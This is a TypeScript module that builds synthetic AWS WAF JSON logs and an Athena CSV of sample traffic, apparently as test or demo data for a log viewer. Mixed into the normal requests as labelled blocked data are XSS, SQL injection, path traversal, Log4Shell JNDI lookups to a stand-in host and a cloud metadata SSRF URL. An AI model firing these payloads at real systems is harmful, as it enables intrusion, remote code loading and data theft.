function mulberry32(seed: number): () => number {
  let a = seed;
  return () => {
    a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

interface Scenario {
  weight: number;
  action: 'ALLOW' | 'BLOCK' | 'COUNT';
  rule: string;
  type: string;
  group?: string;
  uris: [string, string][];
  agents: string[];
  ips: string[];
  methods: string[];
}

const BROWSERS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) Gecko/20100101 Firefox/125.0',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1',
];
const CLEAN_IPS = ['177.45.12.80', '189.12.200.9', '54.210.33.18', '81.169.145.22', '203.0.113.45', '200.147.67.14'];

const SCENARIOS: Scenario[] = [
  {
    weight: 60, action: 'ALLOW', rule: 'Default_Action', type: 'REGULAR',
    uris: [['/', ''], ['/api/v1/products', 'page=2'], ['/login', ''], ['/static/app.js', 'v=42'], ['/api/v1/orders', 'status=open']],
    agents: BROWSERS, ips: CLEAN_IPS, methods: ['GET', 'GET', 'GET', 'POST'],
  },
  {
    weight: 8, action: 'BLOCK', rule: 'AWSManagedRulesCommonRuleSet', type: 'MANAGED_RULE_GROUP', group: 'AWSManagedRulesCommonRuleSet',
    uris: [['/search', 'q=<script>alert(1)</script>'], ['/../../etc/passwd', ''], ['/wp-admin/', ''], ['/comment', 'text=<img src=x onerror=alert(1)>']],
    agents: ['python-requests/2.31.0', 'Nikto/2.5.0', 'curl/8.4.0'], ips: ['45.155.205.233', '103.75.190.12'], methods: ['GET', 'POST'],
  },
  {
    weight: 10, action: 'BLOCK', rule: 'AWSManagedRulesSQLiRuleSet', type: 'MANAGED_RULE_GROUP', group: 'AWSManagedRulesSQLiRuleSet',
    uris: [['/search', "q=' OR 1=1--"], ['/api/user', 'id=1 UNION SELECT username,password FROM users'], ['/login', "user=admin'--"]],
    agents: ['sqlmap/1.7.2#stable (https://sqlmap.org)', 'curl/8.4.0'], ips: ['185.220.101.7', '91.240.118.50'], methods: ['GET', 'POST'],
  },
  {
    weight: 6, action: 'BLOCK', rule: 'AWSManagedRulesKnownBadInputsRuleSet', type: 'MANAGED_RULE_GROUP', group: 'AWSManagedRulesKnownBadInputsRuleSet',
    uris: [['/', 'x=${jndi:ldap://evil.example/a}'], ['/api/v1/products', 'name=${jndi:rmi://198.51.100.9/x}'], ['/cgi-bin/.%2e/.%2e/bin/sh', '']],
    agents: ['${jndi:ldap://evil.example/a}', 'Mozilla/5.0 zgrab/0.x'], ips: ['194.26.29.113', '45.155.205.233'], methods: ['GET', 'POST'],
  },
  {
    weight: 8, action: 'BLOCK', rule: 'RateBasedRule', type: 'RATE_BASED',
    uris: [['/login', ''], ['/api/v1/orders', ''], ['/api/v1/products', 'page=1']],
    agents: ['python-requests/2.31.0'], ips: ['198.51.100.77'], methods: ['POST', 'GET'],
  },
  {
    weight: 8, action: 'COUNT', rule: 'AWSManagedRulesCommonRuleSet', type: 'MANAGED_RULE_GROUP', group: 'AWSManagedRulesCommonRuleSet',
    uris: [['/api/v1/products', 'q=select'], ['/upload', ''], ['/search', 'q=<b>oi</b>']],
    agents: [...BROWSERS, 'curl/8.4.0'], ips: [...CLEAN_IPS.slice(0, 3), '103.75.190.12'], methods: ['GET', 'POST'],
  },
];

const COUNTRY: Record<string, string> = {
  '177.45.12.80': 'BR', '189.12.200.9': 'BR', '200.147.67.14': 'BR', '54.210.33.18': 'US',
  '81.169.145.22': 'DE', '203.0.113.45': 'NL', '45.155.205.233': 'RU', '103.75.190.12': 'IN',
  '185.220.101.7': 'DE', '91.240.118.50': 'FR', '194.26.29.113': 'CN', '198.51.100.77': 'US',
};

export function generateSampleLogs(now: number = Date.now(), count = 120): string {
  const rnd = mulberry32(20240607);
  const pick = <T,>(arr: readonly T[]): T => arr[Math.floor(rnd() * arr.length)] as T;
  const total = SCENARIOS.reduce((s, c) => s + c.weight, 0);
  const lines: string[] = [];

  for (let i = 0; i < count; i++) {
    let r = rnd() * total;
    let sc = SCENARIOS[0] as Scenario;
    for (const c of SCENARIOS) {
      if (r < c.weight) { sc = c; break; }
      r -= c.weight;
    }
    const ip = pick(sc.ips);
    const [uri, args] = pick(sc.uris);
    const ts = now - Math.floor(rnd() * 2 * 60 * 60 * 1000);
    const blocked = sc.action === 'BLOCK';
    const ev = {
      timestamp: ts,
      formatVersion: 1,
      webaclId: 'arn:aws:wafv2:sa-east-1:123456789012:regional/webacl/app-waf/6f1c2a3e-1b2c-4d5e-8f90-abcdef123456',
      terminatingRuleId: sc.rule,
      terminatingRuleType: sc.type,
      action: sc.action,
      terminatingRuleMatchDetails: [],
      httpSourceName: 'ALB',
      httpSourceId: '123456789012-app/prod-alb/50dc6c495c0c9188',
      ruleGroupList: sc.group
        ? [{ ruleGroupId: sc.group, terminatingRule: blocked ? { ruleId: `${sc.group}_match`, action: 'BLOCK' } : null,
            nonTerminatingMatchingRules: sc.action === 'COUNT' ? [{ ruleId: `${sc.group}_match`, action: 'COUNT' }] : [],
            excludedRules: null }]
        : [],
      rateBasedRuleList: sc.rule === 'RateBasedRule'
        ? [{ rateBasedRuleId: 'RateBasedRule', rateBasedRuleName: 'RateBasedRule', limitKey: 'IP', maxRateAllowed: 100, limitValue: ip }]
        : [],
      nonTerminatingMatchingRules: [],
      requestHeadersInserted: null,
      responseCodeSent: blocked ? 403 : null,
      httpRequest: {
        clientIp: ip,
        country: COUNTRY[ip] ?? 'US',
        headers: [
          { name: 'Host', value: 'app.example.com' },
          { name: 'User-Agent', value: pick(sc.agents) },
          { name: 'Accept', value: '*/*' },
        ],
        uri,
        args,
        httpVersion: 'HTTP/2.0',
        httpMethod: pick(sc.methods),
        requestId: `1-${Math.floor(ts / 1000).toString(16)}-${Math.floor(rnd() * 0xffffffff).toString(16).padStart(8, '0')}${i.toString(16).padStart(8, '0')}`,
      },
      labels: sc.group ? [{ name: `awswaf:managed:aws:${sc.group}:match` }] : [],
    };
    lines.push(JSON.stringify(ev));
  }
  lines.push(`{"timestamp": ${now}, "action": "BLOCK", "httpRequest": {"clientIp": "10.0.0.`);
  return lines.join('\n');
}

const pad2 = (n: number, w = 2): string => String(n).padStart(w, '0');

function athenaTime(ms: number): string {
  const d = new Date(ms);
  return `${d.getUTCFullYear()}-${pad2(d.getUTCMonth() + 1)}-${pad2(d.getUTCDate())} ${pad2(d.getUTCHours())}:${pad2(d.getUTCMinutes())}:${pad2(d.getUTCSeconds())}.${pad2(d.getUTCMilliseconds(), 3)}`;
}

const csvCell = (v: string): string => `"${v.replace(/"/g, '""')}"`;

/** CSV no formato exportado pelo Athena (valores entre aspas), com ~50 linhas de um único IP. */
export function generateAthenaSampleCsv(now: number = Date.now()): string {
  const IP = '200.0.85.101';
  const BROWSER = BROWSERS[0] as string;
  const JAVA = 'Java/17.0.9';
  type Row = [offsetSec: number, action: string, method: string, uri: string, args: string, rule: string, ua: string];
  const rows: Row[] = [
    [0, 'ALLOW', 'GET', '/domicilio-eletronico/', '', 'Default_Action', BROWSER],
    [1, 'ALLOW', 'GET', '/domicilio-eletronico/static/app.3f2a1c.js', '', 'Default_Action', BROWSER],
    [1, 'ALLOW', 'GET', '/domicilio-eletronico/static/main.css', 'v=7', 'Default_Action', BROWSER],
    [2, 'ALLOW', 'GET', '/domicilio-eletronico/static/logo.png', '', 'Default_Action', BROWSER],
    [2, 'ALLOW', 'GET', '/domicilio-eletronico/static/fonts/inter.woff2', '', 'Default_Action', BROWSER],
    [3, 'ALLOW', 'GET', '/favicon.ico', '', 'Default_Action', BROWSER],
    [5, 'ALLOW', 'POST', '/domicilio-eletronico/api/v1/auth/token', '', 'Default_Action', BROWSER],
    [6, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/intimacoes', 'status=pendente&page=1', 'Default_Action', BROWSER],
    [8, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/intimacoes/88123', '', 'Default_Action', BROWSER],
    [20, 'ALLOW', 'GET', '/renajud-service/api/v1/veiculos', 'placa=ABC1D23', 'Default_Action', JAVA],
    [21, 'ALLOW', 'GET', '/renajud-service/api/v1/relatorios/lote-0001.csv', '', 'Default_Action', JAVA],
    [22, 'ALLOW', 'GET', '/renajud-service/api/v1/relatorios/lote-0002.csv', '', 'Default_Action', JAVA],
    [23, 'ALLOW', 'GET', '/renajud-service/api/v1/relatorios/lote-0003.csv', '', 'Default_Action', JAVA],
    [24, 'ALLOW', 'GET', '/renajud-service/api/v1/relatorios/lote-0004.csv', '', 'Default_Action', JAVA],
    [25, 'COUNT', 'GET', '/renajud-service/api/v1/relatorios/lote-0005.csv', '', 'Allow_Renajud_Service_Only_From_Tribunais_Hyago_12082026', JAVA],
    [26, 'BLOCK', 'GET', '/renajud-service/api/v1/relatorios/lote-0006.csv', '', 'Allow_Renajud_Service_Only_From_Tribunais_Hyago_12082026', JAVA],
    [40, 'ALLOW', 'GET', '/bacen-service/api/v1/contas', 'cpf=00000000191', 'Default_Action', JAVA],
    [41, 'BLOCK', 'POST', '/bacen-service/api/v1/bloqueios', '', 'Allow_Bacen-Service_Only_From_Tribunais_Hyago_21092026', JAVA],
    [60, 'BLOCK', 'GET', '/swagger-ui/index.html', '', 'Block_Management_Endpoints', 'curl/8.4.0'],
    [61, 'ALLOW', 'GET', '/swagger-ui/swagger-ui.css', '', 'Default_Action', 'curl/8.4.0'],
    [62, 'BLOCK', 'GET', '/v3/api-docs', '', 'Block_Management_Endpoints', 'curl/8.4.0'],
    [63, 'BLOCK', 'GET', '/api-docs', '', 'Block_Management_Endpoints', 'curl/8.4.0'],
    [65, 'BLOCK', 'GET', '/actuator/health', '', 'rate-limit-actuator', 'curl/8.4.0'],
    [66, 'BLOCK', 'GET', '/actuator/env', '', 'rate-limit-actuator', 'curl/8.4.0'],
    [67, 'BLOCK', 'GET', '/actuator/heapdump', '', 'rate-limit-actuator', 'curl/8.4.0'],
    [70, 'BLOCK', 'GET', '/.git/config', '', 'AWS-AWSManagedRulesKnownBadInputsRuleSet', 'curl/8.4.0'],
    [72, 'ALLOW', 'GET', '//renajud-service/api/v1/veiculos', 'placa=XYZ9K88', 'Default_Action', JAVA],
    [90, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/intimacoes', 'status=lida&page=1', 'Default_Action', BROWSER],
    [91, 'ALLOW', 'GET', '/domicilio-eletronico/static/app.3f2a1c.js.map', '', 'Default_Action', BROWSER],
    [95, 'ALLOW', 'POST', '/domicilio-eletronico/api/v1/intimacoes/88123/ciencia', '', 'Default_Action', BROWSER],
    [100, 'BLOCK', 'GET', '/domicilio-eletronico/api/v1/arquivo', 'file=../../../../etc/passwd', 'AWS-AWSManagedRulesLinuxRuleSet', 'curl/8.4.0'],
    [101, 'BLOCK', 'GET', '/bacen-service/api/v1/contas', "cpf=1' OR 1=1--", 'AWS-AWSManagedRulesSQLiRuleSet', 'sqlmap/1.7.2#stable'],
    [102, 'BLOCK', 'GET', '/renajud-service/api/v1/fetch', 'url=http://169.254.169.254/latest/meta-data/', 'AWS-AWSManagedRulesKnownBadInputsRuleSet', 'curl/8.4.0'],
    [103, 'BLOCK', 'POST', '/boaform/admin/formSysCmd', '', 'Block_Management_Endpoints', 'curl/8.4.0'],
    [104, 'BLOCK', 'POST', '/xmlrpc.php', '', 'Block_Management_Endpoints', 'curl/8.4.0'],
    [105, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/busca', 'q=a%20b%20c%2Fd', 'Default_Action', BROWSER],
    [106, 'BLOCK', 'OPTIONS', '/domicilio-eletronico/api/v1/intimacoes', '', 'Block_Management_Endpoints', 'curl/8.4.0'],
    [107, 'BLOCK', 'TRACE', '/', '', 'Block_Management_Endpoints', 'curl/8.4.0'],
    [110, 'BLOCK', 'POST', '/domicilio-eletronico/api/v1/auth/login', '', 'rate-limit-actuator', JAVA],
    [111, 'BLOCK', 'POST', '/domicilio-eletronico/api/v1/auth/login', '', 'rate-limit-actuator', JAVA],
    [112, 'ALLOW', 'POST', '/domicilio-eletronico/api/v1/auth/login', '', 'Default_Action', JAVA],
    [113, 'BLOCK', 'POST', '/domicilio-eletronico/api/v1/auth/login', '', 'rate-limit-actuator', JAVA],
    [114, 'BLOCK', 'POST', '/domicilio-eletronico/api/v1/auth/login', '', 'rate-limit-actuator', JAVA],
    [115, 'ALLOW', 'POST', '/domicilio-eletronico/api/v1/auth/login', '', 'Default_Action', JAVA],
    [120, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/processo/1001', '', 'Default_Action', JAVA],
    [121, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/processo/1002', '', 'Default_Action', JAVA],
    [122, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/processo/1003', '', 'Default_Action', JAVA],
    [123, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/processo/1004', '', 'Default_Action', JAVA],
    [124, 'ALLOW', 'GET', '/domicilio-eletronico/api/v1/processo/1005', '', 'Default_Action', JAVA],
    [125, 'COUNT', 'GET', '/domicilio-eletronico/api/v1/processo/1006', '', 'Allow_Renajud_Service_Only_From_Tribunais_Hyago_12082026', JAVA],
  ];
  const head = ['data_hora', 'action', 'client_ip', 'country', 'method', 'uri', 'args', 'terminatingruleid', 'user_agent'];
  const start = now - 5 * 60 * 1000;
  const lines = [head.map(csvCell).join(',')];
  rows.forEach(([off, action, method, uri, args, rule, ua], i) => {
    lines.push(
      [athenaTime(start + off * 1000 + i * 37), action, IP, 'BR', method, uri, args, rule, ua].map(csvCell).join(','),
    );
  });
  return lines.join('\n');
}
